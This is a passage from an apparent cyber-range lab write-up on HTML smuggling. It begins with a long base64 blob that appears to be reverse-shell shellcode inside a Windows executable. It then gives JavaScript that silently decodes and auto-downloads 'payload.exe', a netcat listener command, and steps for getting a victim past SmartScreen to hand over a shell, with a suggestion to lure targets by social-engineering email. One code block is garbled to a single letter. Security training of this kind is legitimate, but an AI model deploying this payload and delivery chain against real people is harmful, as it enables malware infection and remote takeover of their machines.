AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA/EiD5PDowAAAAEFRQVBSUVZIMdJlSItSYEiLUhhIi1IgSItyUEgPt0pKTTHJSDHArDxhfAIsIEHByQ1BAcHi7VJBUUiLUiCLQjxIAdCLgIgAAABIhcB0Z0gB0FCLSBhEi0AgSQHQ41ZI/8lBizSISAHWTTHJSDHArEHByQ1BAcE44HXxTANMJAhFOdF12FhEi0AkSQHQZkGLDEhEi0AcSQHQQYsEiEgB0EFYQVheWVpBWEFZQVpIg+wgQVL/4FhBWVpIixLpV////11JvndzMl8zMgAAQVZJieZIgeygAQAASYnlSbwCAATSwKh9Y0FUSYnkTInxQbpMdyYH/9VMiepoAQEAAFlBuimAawD/1VBQTTHJTTHASP/ASInCSP/ASInBQbrqD9/g/9VIicdqEEFYTIniSIn5QbqZpXRh/9VIgcRAAgAASbhjbWQAAAAAAEFQQVBIieJXV1dNMcBqDVlBUOL8ZsdEJFQBAUiNRCQYxgBoSInmVlBBUEFQQVBJ/8BBUEn/yE2JwUyJwUG6ecw/hv/VSDHSSP/Kiw5BugiHHWD/1bvwtaJWQbqmlb2d/9VIg8QoPAZ8CoD74HUFu0cTcm9qAFlBidr/1QAAAAD4QQAAAAAAAP////8QQgAAADAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAHkIAAAAAAAAuQgAAAAAAAAAAAAAAAAAAS0VSTkVMMzIuZGxsAABYBFZpcnR1YWxBbGxvYwAABQFFeGl0UHJvY2VzcwAAAAAAAAAAAAgAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA==
```

copy the base 64 encodings.  
  
  
  
2. In the following code snippet, we are implementing a JavaScript Blob and script to enable the dynamic generation of an EXE file on the victim's end. This tactic proves advantageous for attackers as it facilitates the conversion of our code into an executable file format, thereby bypassing various content filters and firewalls

```
l
```

  
  
Code Chunks explanations

  
  
`b64toarray` **Function:**

```
function b64toarray(base64) {
    var bin_string = window.atob(base64);
    var len = bin_string.length;  
    var bytes = new Uint8Array(len);
    for (var i = 0; i < len; i++) {
        bytes[i] = bin_string.charCodeAt(i);
    }
    return bytes.buffer;
}
```

- This function takes a base64 encoded string (`base64`) as input and converts it into a byte array. It first decodes the base64 string using `window.atob()`, then iterates over the characters in the decoded string, converting them to ASCII values and storing them in a Uint8Array.
    

Variables

```
var binary = 'TVqQAAMAAAAEAAAA//8AALgAAAAAAAAAQ-------';
var payloadfilename = 'payload.exe';

```

- `binary`: Contains the base64 encoded string representing binary data content of the "payload.exe" file.
    
- `payloadfilename`: Specifies the name of the file to be downloaded, which is "payload.exe".  
      
    

Creating the downloadable links

```

Copy code
var a = document.createElement('a');
document.body.appendChild(a);
a.style = 'display: none'; 

var blob = b64toarray(binary); // Convert base64 to Blob object
var url = window.URL.createObjectURL(blob);

a.href = url;
a.download = payloadfilename;
a.click();
```

- A new `<a>` element is created dynamically using `document.createElement('a')`.
    
- The newly created `<a>` element is appended to the `<body>` of the HTML document.
    
- The style of the `<a>` element is set to 'display: none', making it hidden from view on the webpage.
    
- The base64 encoded string (`binary`) is converted to a Blob object using the `b64toarray()` function.
    
- A Blob URL is created from the Blob object using `window.URL.createObjectURL(blob)`.
    
- The `href` attribute of the `<a>` element is set to the Blob URL.
    
- The `download` attribute of the `<a>` element is set to `payloadfilename`, specifying the name of the file to be downloaded.
    
- The `<a>` element's `click()` method is invoked programmatically to simulate a click on the link, initiating the download process.
    

Cleanup

```
window.URL.revokeObjectURL(url);
```

- After the download, the Blob URL is revoked using `window.URL.revokeObjectURL(url)`. This is done to release the memory resources associated with the Blob URL.
    

  
  
3. Create the index  
  
Copy the above code into an index.html file. Move the file to the var/www/html directory

![](https://cdn.cyberranges.com/public/user/6617921f8686a6001b6cde2c/24128558_binaryshell.png)

Start Netcat listening on port 1234 which was provided while generating the payload in the Meterpreter profile account and share the link with the Victim.

```
nc -nlvp 1234
```

![](https://cdn.cyberranges.com/public/user/6617921f8686a6001b6cde2c/8bfebdf6_NC123.png)

  
  
  
  
Open the URL from the provided Windows machine -

```
 http://192.168.125.99/
```

Note the download is started automatically, click on Keep, Download insecure file.

![](https://cdn.cyberranges.com/public/user/6617921f8686a6001b6cde2c/efa865a3_download1.png)

Once downloaded run the installer.  
  

> The SmartScreen pop-up might take a few seconds to load. Kindly be patient.
> 
> **TIP**: Click on **More info**, then choose the **Run anyway** option.
> 
> ![](https://cdn.cyberranges.com/public/user/6617921f8686a6001b6cde2c/d96980c8_malicious.png)

Once the application has run we can get a shell from our Kali Linux attackers machine.

![](https://cdn.cyberranges.com/public/user/6617921f8686a6001b6cde2c/6269c2bd_shell2.png)

  
  

Attackers can utilize social engineering emails to entice users with persuasive justifications, encouraging them to install malware by supplying malicious links

## **CONCLUSION**

The HTML smuggling scenario provided valuable insight into the sophisticated techniques attackers employ to deliver malware through HTML pages. They use very persuasive reasons, social engineering tricks and complex obfuscation on the HTML level evading signature-based detection, and diverse attack sequences that may require more user interaction. This is highly effective in gaining initial access.